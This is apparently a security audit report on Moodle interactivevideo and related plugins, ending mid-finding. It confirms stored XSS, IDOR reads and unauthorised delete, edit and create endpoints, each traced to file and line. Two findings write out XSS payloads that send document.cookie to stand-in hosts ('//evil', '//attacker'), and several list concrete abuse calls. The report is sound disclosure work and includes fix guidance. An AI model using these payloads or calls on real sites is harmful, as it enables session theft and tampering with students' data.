**How it fails:** A student in the course posts save_progress for a real content bank interaction with completiondetails = {"id":<valid item id>,"hasDetails":false,"reportView":"##<img src=x onerror=fetch('//evil/?c='+document.cookie)>|d|s|x\" onmouseover=alert(1) y=\"|1"}. The teacher (or a manager) opens the activity Report tab; the crafted string is written into the report cell, breaking out of the class attribute and executing script with the instructor's session — a student-to-teacher privilege escalation, since mod/interactivevideo:view carries no RISK_XSS.

<details><summary>Verification</summary>

I tried to refute this on four fronts (server-side sanitisation, authorisation on the write, escaping on the read, and whether the injection points are really attacker-reachable). All four hold for the attacker.

1. The learner writes the string. `ajax.php:206` reads `completiondetails` as `PARAM_RAW` and hands it to `interactivevideo_util::save_progress` (`ajax.php:212-228`). The action is gated by `require_capability('mod/interactivevideo:view', $modulecontext)` plus `require_user_access($userid, $modulecontext, 'mod/interactivevideo:editreport')` (`ajax.php:197-200`), so a student can write **their own** record — which is exactly what the scenario needs. `mod/interactivevideo:view` is declared in `db/access.php:77-87` with no `riskbitmask`, i.e. no `RISK_XSS`, and is CAP_ALLOW for student/guest.

2. The server stores it verbatim. `locallib.php:581-600` validates only that `completiondetails` decodes to an object with a numeric `id`, that the id is a real gradable item of this activity (`get_completion_items`), normalises `hasDetails`, and clamps `xp`. `reportView` is never inspected, never length-limited, never HTML-filtered. The re-encode at `locallib.php:599` (`json_encode($completion)`) preserves the payload (PHP escapes `/` but not `<`/`>`, and JS `JSON.parse` restores it), and `locallib.php:644` appends the client's JSON string straight into the stored array (`$cdetails[] = $completiondetails;`), persisted at `locallib.php:647`. The only other server-side touch of `reportView` is on the *teacher's* XP-override path (`locallib.php:2152-2168`), and that `clean_param($reportview, PARAM_RAW)` is a no-op — no sanitiser exists anywhere. Grep for `reportView` across `*.php` returns only those override/patch sites and `report_helper::patch_report_view_xp` (`classes/report_helper.php:323-364`), which does pipe-splitting, not escaping.

3. The teacher reads it as HTML. `report.php:25-40` gates on `report_helper::validate_access(...)` (the report tab, viewreport-level), and the row data comes from `interactivevideo_util::get_report_data_by_group` whose SQL selects `ac.completiondetails` raw (`locallib.php:918`, `locallib.php:932`) — no `s()`, `format_text`, or `clean_text` on the way out. `amd/src/report.js:344-352` does `JSON.parse(data.completiondetails).map(x => JSON.parse(x))` and passes the object to the type module; DataTables writes the returned string as cell HTML.

4. Both interpolation sites are real. `plugins/contentbank/amd/src/util.js:354-372`: `rdata[0..2]` land inside a single-quoted `data-bs-title='…'` on an element carrying `data-bs-html="true"`, and `rdata[3]` lands in `<i class="${rdata[3]}"></i>` — a `"` in segment 3 (e.g. `x"><img src=x onerror=…>`) closes the tag and injects markup that loads immediately, no hover required; a `'>` in segment 0 does the same out of the title attribute. The candidate's specific `onmouseover` payload would need a hover, but a break-out payload does not, so the scenario holds in substance. The fallback branch `amd/src/report.js:386` and the base implementation `amd/src/type/base.js:1668-1686` interpolate `details.reportView` (and its `|`-split segments, again with `data-html="true"`) with identical rawness — so the bug is not confined to the contentbank subplugin, and forcing `reportView` not to start with `##` just routes the payload through `base.js` instead. The same shape is duplicated in the dependants (`~/dev/moodle-local_ivh5pupload/amd/src/utils.js:410`, `local_ivpoll`, `local_ivquiz`, `mod_flexbook/amd/src/report.js:365`).

Traps checked: this finding does not depend on any `cmid`/instance-id interpretation — `ajax.php:194-195` resolves the context from the instance id via `resolve_instance_context`, correctly, and the authorisation there is not what is broken. `prop`/`editmode` are not involved. No learner path is broken by fixing this (the fix is server-side recomputation or escaping at render, not a capability change).

Net effect: any student enrolled in the course can persist markup that executes in the browser of any teacher or manager who opens the activity's Report tab — a student-to-teacher stored XSS. Severity high is correct; not critical only because it needs a teacher to open the report and is scoped to one activity.

Files: /Users/uaiblaine/dev/moodle-mod_interactivevideo/plugins/contentbank/amd/src/util.js:354, /Users/uaiblaine/dev/moodle-mod_interactivevideo/amd/src/report.js:386, /Users/uaiblaine/dev/moodle-mod_interactivevideo/amd/src/type/base.js:1668, /Users/uaiblaine/dev/moodle-mod_interactivevideo/locallib.php:581-647, /Users/uaiblaine/dev/moodle-mod_interactivevideo/ajax.php:206.

</details>

---

### local_ivform get_log: reads any user's form submission with no login, context or capability check

**Where:** `/Users/uaiblaine/dev/moodle-local_ivform/classes/external/get_log.php:75`  
**Verdict:** CONFIRMED

execute() validates parameter types and nothing else -- no require_login(), no validate_context(), no require_capability(), and no comparison of $userid against $USER->id. Line 75 fetches the interactivevideo_log (or flexbook_log) row keyed on the request's userid, cmid and annotationid with char1='form', and lines 82-105 rewrite its text1/text2/text3 through file_rewrite_pluginfile_urls() using the caller-supplied $contextid before returning the whole record as JSON. text1 holds the full serialised form submission (every answer the student typed, plus the @@PLUGINFILE@@ references to their uploads). cmid here is the interactivevideo instance id and annotationid the item id, both small enumerable integers. Registered ajax=true in db/services.php:31.

**How it fails:** Any user with a session calls local_ivform_get_log with userid=<any user>, cmid=<instance id>, annotationid=<item id>, contextid=<anything>. The full JSON of that user's form submission is returned, including free-text answers, for activities in courses the caller has no relationship with; iterating userid dumps the whole cohort's submissions.

<details><summary>Verification</summary>

Real, reachable IDOR. /Users/uaiblaine/dev/moodle-local_ivform/classes/external/get_log.php:62-108 — execute() runs validate_parameters() (line 63), then queries the log table at lines 75-80 on the caller-supplied userid/cmid/annotationid with char1='form', and returns json_encode($record) at line 106. No require_login(), no validate_context(), no require_capability(), and no $USER->id comparison exists anywhere in the file. db/services.php:31-37 registers it ajax=>true, type=>'read', with no 'capabilities' entry, so nothing outside the function constrains it either.

The leaked payload is the full submission: classes/submitform_form.php:1103 sets $text1 = json_encode($data) over the submitted form data and 1110 writes it to the log row, so text1 is every answer the student typed.

Serving other users' rows is the intended report behaviour on the client side — amd/src/main.js:842-843 getCompletionData(annotation, userid) calls fetchSubmissionLog(ctx, userid), and amd/src/form_context.js:56-66 forwards that arbitrary userid — which is precisely why the missing server-side gate is exploitable rather than theoretical: the parameter is already a first-class input.

cmid trap applied and it does not rescue the finding. form_context.js:59 sends cmid: annotation.annotationid for the IV path, i.e. the interactivevideo INSTANCE id, matching interactivevideo_log.cmid; the flexbook branch sends self.cm against flexbook_log. Both are consistent lookups, and in neither case is the value ever resolved to a course module or context, so the trap changes nothing about authorisation — it only means the attacker enumerates instance ids rather than cm ids, both small integers.

One correction to the candidate, which is why I downgrade from critical: the title's "no login" is false. core_external\external_api::call_external_function() at /Users/uaiblaine/dev/moodle-501/public/lib/external/classes/external_api.php:216-225 enforces isloggedin() and require_sesskey() for any function that does not set loginrequired=false, and this one does not. So the endpoint is not anonymous and not CSRF-reachable; the actor must hold an authenticated session and its own sesskey (any student, or a guest session where guest login is enabled). The failure_scenario as written — "any user with a session" — holds exactly, including cross-course enumeration of arbitrary userids.

Also narrowing the candidate's file claim: the caller-supplied $contextid at lines 82/91/100 only builds pluginfile URLs. interactivevideo_pluginfile() at /Users/uaiblaine/dev/moodle-mod_interactivevideo/lib.php:495-499 does require_login($course, true, $cm) for the text1 filearea, so fetching the uploads themselves still requires course access. The free-text JSON body leaves with no check at all, which is the confirmed impact.

Fix: derive the cm/context from the log row's cmid (instance id) via get_coursemodule_from_instance, validate_context(), require_login, and require either $params['userid'] === $USER->id or mod/interactivevideo:viewreport on the derived context. The sibling download_submission_files.php in the same directory should be checked for the same omission.

</details>

---

### local_ivreaction get_comment: returns any interactivevideo_log row by id, not just reaction rows

**Where:** `/Users/uaiblaine/dev/moodle-local_ivreaction/classes/external/post.php:881`  
**Verdict:** CONFIRMED

default_validation() (line 964) validates only the caller-chosen $contextid and requires mod/interactivevideo:view there -- a capability every student holds in their own activity. get_comment() then runs get_record_sql(... FROM {interactivevideo_log} il JOIN {user} u ... WHERE il.id = :id) at line 881 with the id straight from the JSON payload. There is no char1='reaction' filter, no cmid filter, no ownership check and no link between the row and the validated context. interactivevideo_log is the shared table for every content type: private notes (char2='note', which get_comments deliberately restricts to the owner at line 533), unshared Q&A, quiz attempt payloads written by local_ivquiz (ajax.php:64, char1='quiz', text2 = full attempt data), poll votes and local_ivform submissions. The row is returned in full, joined with the author's user record. shared_comment() (line 1080) contains the ownership/teacher checks that get_comment lacks, but get_comment is itself exported as local_ivreaction_get_comment (db/services.php:71).

**How it fails:** A student calls local_ivreaction_get_comment with contextid=<their own activity context> and jsondata={"id":N}, incrementing N. Each call returns another user's private note, unanswered question, quiz attempt data or form submission from anywhere on the site, together with the author's name.

<details><summary>Verification</summary>

Traced end to end; the candidate holds.

EXPORT: /Users/uaiblaine/dev/moodle-local_ivreaction/db/services.php:71-78 registers `local_ivreaction_get_comment` -> `local_ivreaction\external\post::get_comment` with `'ajax' => true`, so any authenticated browser session can invoke it via lib/ajax/service.php. The JS wrapper (amd/src/services/reactionService.js:29-43) shows the calling shape: args {contextid, jsondata:JSON.stringify(...)}.

GATE: post.php:964-981 `default_validation()` does only: validate_parameters (contextid PARAM_INT, jsondata PARAM_RAW, post.php:41-51) -> context::instance_by_id($params['contextid']) -> validate_context() -> reject guest/not-logged-in -> require_capability('mod/interactivevideo:view', $context). That capability is CAP_ALLOW for the student archetype (/Users/uaiblaine/dev/moodle-mod_interactivevideo/db/access.php:77-87), so any student satisfies it using their OWN activity context. Nothing links that context to the row fetched next.

QUERY: post.php:881-892 runs get_record_sql("SELECT il.id AS cid, il.* <userfields>, (subselect child_count) FROM {interactivevideo_log} il JOIN {user} u ON u.id = il.userid WHERE il.id = :id", ['id' => $jsondata['id']]). The id is bound (no SQLi) but completely unconstrained: no cmid, no annotationid, no char1/char2 type filter, no userid ownership check, no relation to the validated context. The cmid-means-instance-id trap is irrelevant here because there is no cmid predicate in either meaning. The full row is returned and JSON-encoded (post.php:898-921), decorated with the author's fullname (908) and user picture (907).

CONTRAST PROVING INTENT: in the same file, get_comments() scopes by il.cmid + il.annotationid + il.char2 (post.php:624-626) and forces `il.userid = :userid` for notes (532-534). shared_comment() (post.php:1058) carries precisely the checks get_comment lacks: char2==='qa' requires owner, mod/interactivevideo:edit, or being mentioned (1080-1086); char2==='note' requires owner or edit capability (1089-1091). It then calls get_comment() as a raw fetcher (1093, 1112, 1123). get_comment is an internal helper that was additionally exported as its own WS.

SHARED TABLE CONFIRMED: interactivevideo_log is the generic per-interaction user-data table (mod_interactivevideo/db/install.xml:99-124, char1..char6/text1..text3). local_ivquiz/ajax.php:57-73 writes quiz attempt payloads there (char1='quiz', text2=$attemptdata) and its own reader at ajax.php:80-89 rejects any userid != $USER->id; local_ivform stores submissions with char1='form' (local_ivform/classes/external/get_log.php:73-79); local_ivreaction itself stores private notes with char2='note' (post.php:188-193). mod_flexbook uses a separate flexbook_log table, so it is not reachable through this hole.

END TO END: an authenticated non-guest enrolled in any one interactivevideo activity calls local_ivreaction_get_comment with contextid = their own module context and jsondata {"id":N}, incrementing N, and reads any interactivevideo_log row site-wide — other users' private notes, unshared Q&A, quiz attempt data (answers) and form submissions — together with the author's name and picture. No write or integrity impact and an authenticated account is required, which is why I set high rather than critical; breadth (whole site, trivial enumeration, personal data plus academic-integrity exposure) keeps it above medium.

</details>

---

### local_ivreaction delete_comment: deletes comments site-wide with no ownership or activity check

**Where:** `/Users/uaiblaine/dev/moodle-local_ivreaction/classes/external/post.php:785`  
**Verdict:** CONFIRMED

After default_validation() (mod/interactivevideo:view on a context the caller picks), delete_comment() takes $commentid = $jsondata['intg1'] and $type = $jsondata['char2'] from the payload and issues two unconditional deletes: delete_records('interactivevideo_log', ['intg2' => $commentid, 'char2' => $type, 'char1' => 'reaction']) at line 785 and the same with 'intg1' => $commentid at line 786. Neither statement is constrained by cmid, by the validated context, or by userid, and the row is never read back to check $comment->userid == $USER->id. The client-side gate (amd/src/main.js renderComment, 'candelete' => comment.userid == self.userid || iseditor) is the only ownership check in the whole flow. Registered ajax=true in db/services.php:55.

**How it fails:** A student in any course calls local_ivreaction_delete_comment with contextid=<their own activity context> and jsondata={"intg1":<any comment's intg1>,"char2":"comment"}. The target comment and all of its replies are destroyed, including in activities and courses the attacker cannot see; looping over intg1 wipes every discussion thread on the site.

<details><summary>Verification</summary>

Traced end to end; the candidate holds, with two small corrections (line number, and the harvesting mechanism).

**The gate.** `local_ivreaction_delete_comment` is registered `ajax => true`, `type => write` (/Users/uaiblaine/dev/moodle-local_ivreaction/db/services.php:55-62), so it is callable from any logged-in session via `/lib/ajax/service.php` with a sesskey. `delete_comment()` (/Users/uaiblaine/dev/moodle-local_ivreaction/classes/external/post.php:769) does exactly one authorisation step: `self::default_validation($contextid, $jsondata)` at line 772. That helper (post.php:964-981) instantiates the **caller-supplied** contextid (`\context::instance_by_id($params['contextid'])`, line 971), calls `validate_context()`, rejects guests, and requires `mod/interactivevideo:view` on that same caller-chosen context (line 979). `mod/interactivevideo:view` is `student => CAP_ALLOW` (/Users/uaiblaine/dev/moodle-mod_interactivevideo/db/access.php:77-86), so every enrolled student satisfies it on their own activity's context. The returned `$context` is then never used again in `delete_comment` — it is assigned and dropped.

**The deletes.** post.php:780-787:
```php
$type = $jsondata['char2'];
$commentid = $jsondata['intg1'];
$DB->delete_records('interactivevideo_log', ['intg2' => $commentid, 'char2' => $type, 'char1' => 'reaction']);
$DB->delete_records('interactivevideo_log', ['intg1' => $commentid, 'char2' => $type, 'char1' => 'reaction']);
```
(the second delete is at **line 787**, not 786 as the candidate states). Neither statement carries `cmid`, `annotationid`, `userid`, or anything derived from `$context`. The row is never read back, so `userid == $USER->id` is never compared. The only ownership test in the entire flow is client-side: `'candelete': comment.userid == self.userid || self.options.iseditor` at /Users/uaiblaine/dev/moodle-local_ivreaction/amd/src/main.js:1754 (and :1811 for replies), which merely decides whether the dropdown item in `templates/actions.mustache:38-44` is rendered. Deleting is unconditionally cascading: the first statement removes every child whose `intg2` equals the target.

**The cmid trap does not rescue this.** The trap only matters where a `cmid` is compared against something; here there is no `cmid` predicate at all, in either meaning. The key is `intg1`, which is not a DB id either — main.js:518, 627, 2234 generate it client-side as `new Date().getTime()`, and it is rendered into the DOM as `data-uid` (templates/comment/comment.mustache:24, reply.mustache:23, note.mustache:29) and read straight back out by the delete handler (main.js:1263).

**Reachability of the two impact tiers.**
- *Within any activity the attacker can open*: fully trivial and needs no guessing — `intg1` for every other user's comment/question/reply is already in the attacker's own DOM as `data-uid`, and `get_comments` returns `il.*` including `intg1` for all authors. A student deletes a peer's or a teacher's thread and all its replies with one call.
- *Site-wide, across courses the attacker cannot see*: the candidate's phrasing ("looping over intg1") is the weak part — `intg1` is an epoch-ms value, so blind enumeration is ~3e10 requests and the response is a fixed `'success'` with no rowcount, giving no oracle. But the scenario still holds end to end by a better route in the same class: `get_comments()` (post.php:409) runs the same `default_validation`, then binds `'cmid' => $jsondata['cmid']` and `'annotationid' => $jsondata['annotationid']` straight from the payload into the query at post.php:618-625 and 646-652, with no tie to `$context`. Those are small enumerable integers (instance id and item id). So a student in one course reads every reaction thread on the site through `get_comments`, harvests each `intg1`, and feeds them to `delete_comment`. Permanent — `delete_records`, no soft delete, no event, no audit trail.

**Severity.** Downgrading critical to high: it requires an authenticated, non-guest account with an enrolment somewhere on the site (the lowest realistic bar, but not unauthenticated), and the blast radius is the reaction plugin's comment/QA/note content rather than core data or code execution. Within that radius it is unbounded, cross-course, and irreversible.

</details>

---

### local_ivreaction edit_comment: overwrites text1 of any log row, including non-reaction rows

**Where:** `/Users/uaiblaine/dev/moodle-local_ivreaction/classes/external/post.php:825`  
**Verdict:** CONFIRMED

edit_comment() fetches the row with get_record('interactivevideo_log', ['id' => $jsondata['id']], '*', MUST_EXIST) at line 825 -- no char1='reaction' constraint, no cmid constraint, no check that $comment->userid == $USER->id -- then sets $comment['text1'] = json_encode($jsondata['text1']) and $comment['char3'] from the payload and calls update_record() at line 837. The only gate is default_validation()'s mod/interactivevideo:view on a caller-chosen context. Because text1 is where local_ivform stores serialised submissions and local_ivpoll stores selected options, a caller can silently rewrite records belonging to other content types as well as impersonate another author's comment text. (Note also line 824 decodes the raw $jsondata argument rather than $params['jsondata'], bypassing the validated copy.) Registered ajax=true in db/services.php:63.

**How it fails:** A student calls local_ivreaction_edit_comment with contextid=<their own activity context> and jsondata={"id":<victim row id>,"text1":{"body":"<attacker text>"}}. The victim's comment now shows attacker-authored content under the victim's name and avatar; pointed at a poll or form log row the same call corrupts that submission's stored answers.

<details><summary>Verification</summary>

Traced end to end; every load-bearing element holds.

**The gate.** `/Users/uaiblaine/dev/moodle-local_ivreaction/classes/external/post.php:964-981` — `default_validation()` does `\context::instance_by_id($params['contextid'])`, `validate_context()`, guest rejection, then `require_capability('mod/interactivevideo:view', $context)`. The context is entirely caller-chosen; nothing ties it to the record later acted on. `mod/interactivevideo:view` is a student-default capability, so any enrolled non-guest user passes by naming a context they legitimately hold.

**The unconstrained write.** `post.php:825-827` fetches `interactivevideo_log` by `['id' => $jsondata['id']]` alone — no `char1 = 'reaction'`, no `cmid`, no `annotationid`, no `userid == $USER->id`. `post.php:832-833,835` then set `timemodified`, `text1 = json_encode($jsondata['text1'])` and `char3` from the payload, and `post.php:837` writes it back with `update_record`. Compare `delete_comment` at `post.php:784-786`, which *does* constrain on `char1 = 'reaction'` — that contrast is the tell that the omission in `edit_comment` is a defect, not a convention.

**Reachability.** `db/services.php:63-70` registers `local_ivreaction_edit_comment` with `'ajax' => true, 'type' => 'write'`. `amd/src/services/reactionService.js:53` → `amd/src/main.js:1440,1495,2243` show the intended shape: the client sends `{id, text1:{body,...}, char3}` with `M.cfg.contextid`. Both halves are attacker-controlled; `interactivevideo_log.id` is a sequential PK, and `get_comment` (`post.php:868-887`) already fetches any row by bare id, so enumeration is trivial.

**Cross-content-type blast radius confirmed.** `text1` on this table is not reaction-only: `/Users/uaiblaine/dev/moodle-local_ivpoll/classes/external/submit_poll.php:114` stores a learner's selected options as `$record->text1 = $params['options']` with `char1 = helper::LOG_TYPE_POLL`, read back via `json_decode($record->text1)` at `moodle-local_ivpoll/classes/helper.php:234`; `/Users/uaiblaine/dev/moodle-local_ivform/classes/submitform_form.php:995-1002` inserts submissions with `char1 = 'form'` and the body in `text1`, read back at `moodle-local_ivform/classes/external/get_log.php:75-89`. So a caller can rewrite another user's poll vote or form submission from an unrelated course.

**cmid trap does not rescue it.** The trap matters when a finding asserts a `cmid` check means one thing or another. Here there is no `cmid` predicate at all — neither instance id nor `course_modules.id` is consulted — so the ambiguity is irrelevant and cannot make the query narrower than it looks.

**Impersonation and the HTML sink are real.** `userid` is untouched, and `get_comments` joins `{user}` for name/avatar, so the victim's row renders the attacker's body under the victim's identity. `templates/comment/body.mustache:22` emits `{{{comment.text1.body}}}` triple-stashed, and no `format_text`/`clean_text` appears anywhere in `post.php`'s `text1` handling (only mention decoding, lines 677-706, 910-916) — so the injected body is raw HTML delivered to whoever reads that thread, including teachers.

**Corrections to the candidate.** (1) The parenthetical about line 824 is wrong: `jsondata` is `PARAM_RAW` (`post.php:44`), so `$params['jsondata']` is byte-identical to `$jsondata` and nothing is bypassed — it is a consistency wart, not a flaw. (2) Only `text1`, `char3` and `timemodified` are writable; the row cannot be re-parented, moved between activities, or reassigned to another user, so "silently rewrite records belonging to other content types" is accurate for the answer payload but not for row ownership or placement.

Severity lowered from critical to high: it needs an authenticated enrolled account, yields no admin path or bulk data disclosure, and the raw-HTML sink is reachable from the already-permitted `create` path on one's own comment — so the ownership gap widens the audience rather than creating the sink. What it does grant is cross-course, cross-content-type destructive tampering with learner submissions by any student, with no ownership check whatsoever.

Fix shape: constrain the fetch to `['id' => ..., 'char1' => 'reaction']`, derive the module context from the row's own `cmid`/`annotationid` (instance-id semantics, per the repo's `resolve_*_context()` helpers) and require it to equal the validated context, and require `$comment->userid == $USER->id` unless the caller holds the relevant edit/moderate capability in that derived context.

</details>

---

### local_ivreaction update_field: sets an arbitrary column of an arbitrary log row

**Where:** `/Users/uaiblaine/dev/moodle-local_ivreaction/classes/external/post.php:1192`  
**Verdict:** CONFIRMED

update_field() reads $jsondata['field'] and $jsondata['value'] from the request, loads any interactivevideo_log row by the payload's id (line 1178, no ownership or activity filter), and calls set_field('interactivevideo_log', $field, $value, ['id' => $comment->id]) at line 1192. The only guard is property_exists($comment, $field) at line 1188, which restricts the identifier to real columns of the row (so this is not SQL injection) but permits every column: userid, cmid, annotationid, completionid, char1, char2, char3, intg1..4, text1..3, timecreated. Authorisation is only mod/interactivevideo:view on a caller-chosen context. Registered ajax=true in db/services.php:103.

**How it fails:** A student calls local_ivreaction_update_field with contextid=<their own activity context> and jsondata={"id":<victim comment id>,"field":"userid","value":<attacker id>,"returncomment":0} to reassign authorship of someone else's post to themselves, or field="char1" to move an arbitrary quiz/form log row into the reaction namespace where the other reaction endpoints will then read and delete it.

<details><summary>Verification</summary>

Verified end to end; attempted refutation on three fronts and it survived all of them.

AUTHORISATION GATE IS AS CLAIMED. /Users/uaiblaine/dev/moodle-local_ivreaction/classes/external/post.php:964-981 (default_validation) resolves the context from the caller-supplied id (`\context::instance_by_id($params['contextid'])`, line 971), calls validate_context (973), rejects guests/logged-out (975-977), then require_capability('mod/interactivevideo:view', $context) (979). That capability is granted to the student archetype by default — /Users/uaiblaine/dev/moodle-mod_interactivevideo/db/access.php:77-87 lists guest/student/teacher/editingteacher/manager => CAP_ALLOW. So any enrolled student passes the gate on their own activity's module context.

THE ACTED-UPON ROW IS UNRELATED TO THE AUTHORISED CONTEXT. post.php:1178-1180 fetches `get_record('interactivevideo_log', ['id' => $jsondata['id']], '*', MUST_EXIST)` — filtered by primary key alone. No cmid, no annotationid, no userid, no `char1 = 'reaction'` scoping. $context is never referenced again after line 1172. This is a textbook IDOR: the object authorised and the object mutated have no relationship, so it reaches every interactivevideo_log row site-wide, across courses and across content types.

THE cmid TRAP DOES NOT REFUTE IT — IT AGGRAVATES IT. The endpoint never uses cmid for authorisation at all, so there is no instance-id-vs-course_modules.id confusion working in the defender's favour. And because interactivevideo_log.cmid holds the interactivevideo INSTANCE id ($cm->instance), writing field="cmid" relocates a log row into a different instance directly, with no course_modules involvement.

THE ONLY FIELD GUARD IS A TYPE CHECK, NOT A FILTER. post.php:1188 `property_exists($comment, $field)` — $comment is a stdClass from get_record(..., '*'), so its properties are precisely the columns of interactivevideo_log per /Users/uaiblaine/dev/moodle-mod_interactivevideo/db/install.xml:101-123: id, userid, cmid, annotationid, completionid, attachments, intg1-6, char1-6, text1-3, timecreated, timemodified. All are writable at post.php:1192 `$DB->set_field('interactivevideo_log', $field, $value, ['id' => $comment->id])`. The candidate correctly characterises this as arbitrary-column write and explicitly NOT SQL injection — property_exists does confine the interpolated identifier to real column names. Minor addition the report missed: 'id' itself passes property_exists, so the primary key is rewritable too.

INTENDED CLIENT USE IS FAR NARROWER, CONFIRMING THE BREADTH IS UNINTENDED. The only two callers send field:'text2' (unflag) at /Users/uaiblaine/dev/moodle-local_ivreaction/amd/src/main.js:1136 and field:'intg4' (resolved) at main.js:2303.

REACHABLE WITHOUT A TOKEN. /Users/uaiblaine/dev/moodle-local_ivreaction/db/services.php:103-110 registers local_ivreaction_update_field with 'ajax' => true, and $services = [] (line 121), so it is session-callable via core/ajax exactly as reactionService.js:57 does.

FAILURE SCENARIO HOLDS. field="userid" reassigns authorship of another user's post and additionally breaks GDPR deletion, which keys on userid (/Users/uaiblaine/dev/moodle-mod_interactivevideo/locallib.php:2040-2049). field="char1" moves another content type's log row into the reaction namespace, where delete_comment (post.php:769-795) deletes purely on intg1/char2/char1='reaction' with no context check either — the two endpoints compose into cross-activity destruction of other users' interaction data.

SEVERITY held at high rather than raised: requires an authenticated enrolled user, is confined to a single table, and does not directly write the grade columns in interactivevideo_completion (though completionid repointing brushes that boundary).

</details>

---

### local_ivreaction create: posts as an arbitrary user into an arbitrary activity

**Where:** `/Users/uaiblaine/dev/moodle-local_ivreaction/classes/external/post.php:296`  
**Verdict:** CONFIRMED

create() takes the decoded JSON payload as the record to insert: line 296 sets $jsondata['userid'] = $jsondata['userid'] ?? $USER->id -- i.e. the client may supply the author id -- and line 302 passes the whole array to insert_record('interactivevideo_log', $jsondata). cmid, annotationid, char2 ('comment'/'qa'/'note'/'reaction'), intg1-4 and char3 all come from the request and are never checked against the context validated in default_validation(), which only requires mod/interactivevideo:view somewhere. Nothing enforces one reaction per user either.

**How it fails:** A student calls local_ivreaction_create with contextid=<their own activity context> and jsondata containing userid=<a teacher's id>, cmid=<an instance in another course>, char2="comment", text1={"body":"..."}. A comment attributed to the teacher appears in a course the attacker is not enrolled in; repeating with char2="reaction" stuffs the reaction counters.

<details><summary>Verification</summary>

Traced end to end; every link holds.

**The gate.** `local_ivreaction\external\post::create()` (`/Users/uaiblaine/dev/moodle-local_ivreaction/classes/external/post.php:290`) calls only `self::default_validation()`. That helper (same file, :964-981) does `\context::instance_by_id($params['contextid'])` → `validate_context()` → `require_capability('mod/interactivevideo:view', $context)`. The context is entirely caller-chosen, and `mod/interactivevideo:view` is CAP_ALLOW for `student` (and `guest`) in `/Users/uaiblaine/dev/moodle-mod_interactivevideo/db/access.php:77-87`. So the attacker only needs to be a student in any one interactivevideo activity. `grep 'require_capability\|has_capability'` over the whole 1275-line file returns exactly three hits — :979 (this one), :1081 and :1089 (both in the edit path) — so there is no second gate on create.

**The sink.** Lines 294-302 are contiguous and unguarded:
```php
[$params, $context] = self::default_validation($contextid, $jsondata);
$jsondata = (array) json_decode($params['jsondata'], true);
$jsondata['userid'] = $jsondata['userid'] ?? $USER->id;   // :296 client wins
$jsondata['timecreated'] = time();
$jsondata['timemodified'] = $jsondata['timecreated'];
$jsondata['text1'] = json_encode($jsondata['text1'] ?? '');
$jsondata['id'] = $DB->insert_record('interactivevideo_log', $jsondata);  // :302
```
Nothing between the validation and the insert touches `cmid`, `annotationid`, `char2`, `char3`, `intg1-4` or `completionid`, and nothing compares any of them to `$context`. `pgsql_native_moodle_database::insert_record()` (`/Users/uaiblaine/dev/moodle-501/public/lib/dml/pgsql_native_moodle_database.php:1176-1198`) silently drops keys that are not columns and inserts the rest verbatim, so the surplus client keys (`htmlmessage`, `replyto`, `tabs`) do not break the insert — they are discarded, and every field the candidate names is a real column of `interactivevideo_log` (`/Users/uaiblaine/dev/moodle-mod_interactivevideo/db/install.xml`, `userid`, `cmid`, `annotationid`, `completionid`, `intg1-6`, `char1-6`, `text1-3`).

**The `??` is not theoretical.** The shipped client always sends `userid`, so the fallback never fires in practice: `amd/src/main.js:509-511` (`userid: self.userid, cmid: self.interaction, annotationid: reaction.id`) and `main.js:2226-2236` for the emoji path. `services/reactionService.js:31-33` passes the object straight through as `JSON.stringify(jsondata)`, and `db/services.php` registers `local_ivreaction_create` with `'ajax' => true`, so a student can POST it to `/lib/ajax/service.php` with their own sesskey.

**The cmid trap does not refute it.** The candidate correctly treats `cmid` as the interactivevideo *instance* id, matching `db/install.xml`'s own corrected key comment ("Despite the name, this holds the interactivevideo instance id") and confirmed by `main.js` passing `self.interaction` and by the notification URL built at post.php:324-328 (`view.php?i=<cmid>`). No direction error either way.

**Impact is observable, not just stored.** `get_comments()` (post.php:620-633) selects `FROM {interactivevideo_log} il JOIN {user} u ON u.id = il.userid` filtered only on `il.cmid`, `il.annotationid` and `il.char2`, returning `core_user\fields::for_userpic()->with_name()` — so an injected row renders in the reaction panel under the spoofed user's name and avatar. The reaction counter query at post.php:214-222 is a bare `GROUP BY char3` with no per-user uniqueness anywhere on the server, confirming the counter-stuffing leg.

**Two honest qualifications, neither fatal.** (1) The impersonation leg needs nothing beyond ids the attacker already has on their own page — post as the teacher into their own activity. (2) The cross-course leg is *blind*: the attacker must enumerate a valid (instance id, annotation id) pair — both small sequential integers, so enumerable, but `create` returns success either way, and in SEPARATEGROUPS comment mode the row is additionally filtered by the `JOIN {groups_members} gm ON gm.userid = il.userid` at post.php:625, so the spoofed author must be a group member for it to display. That narrows the cross-course variant; it does not narrow the impersonation.

Worth folding in when this is fixed: `completionid` is also client-supplied and inserted unchecked at :302, pointing the log row at an arbitrary completion record — same defect class, same line.

Severity stays **high**: authenticated-student integrity break — forged authorship attributed to a teacher, unbounded writes into `interactivevideo_log` rows whose `cmid` was never checked against the authorising context, plus notification spam (post.php:351-357, 374-381 send messages to arbitrary `replyto`/mention user ids). Not critical: no privilege escalation, no read of data the attacker could not otherwise reach.

</details>

---

### local_ivreaction: stored XSS -- comment bodies are stored raw and rendered with a triple-stash

**Where:** `/Users/uaiblaine/dev/moodle-local_ivreaction/templates/comment/body.mustache:22`  
**Verdict:** CONFIRMED

The comment body is authored client-side from a contenteditable ($form.html() at amd/src/main.js:490 and :594), sent as text1.body, and stored by post::create with only $jsondata['text1'] = json_encode(...) at classes/external/post.php:299 -- no clean_text(), no format_text(), no PARAM filtering (jsondata is PARAM_RAW). edit_comment (post.php:833) stores it raw as well. On the way out, get_comments/get_comment return text1 untouched, renderComment (amd/src/main.js:1718-1783) only rewrites {mention} and timestamp markers, and templates/comment/body.mustache:22 emits {{{comment.text1.body}}} -- unescaped. templates/comment/comment.mustache:34 and reply.mustache:31 do the same for userpicture. Every user who opens the reaction panel of that interaction, including editing teachers, executes the stored markup.

**How it fails:** A student posts a comment whose body is <img src=x onerror="fetch('//attacker/'+document.cookie)">. When the teacher opens the comment panel to moderate, the script runs in the teacher's session in the Moodle origin -- with mod/interactivevideo:edit and course management rights available to it.

<details><summary>Verification</summary>

Traced end to end; the candidate holds.

STORAGE (raw): classes/external/post.php:299 `$jsondata['text1'] = json_encode($jsondata['text1'] ?? '');` then insert_record at :302. edit_comment does the same at post.php:833. `jsondata` is PARAM_RAW (default_parameters), so the value is not constrained by the contenteditable — the WS can be called directly with arbitrary markup. A grep for clean_text|format_text|PARAM_CLEANHTML|purify|sanitiz across classes/, amd/src/, lib.php and templates/ returns zero hits.

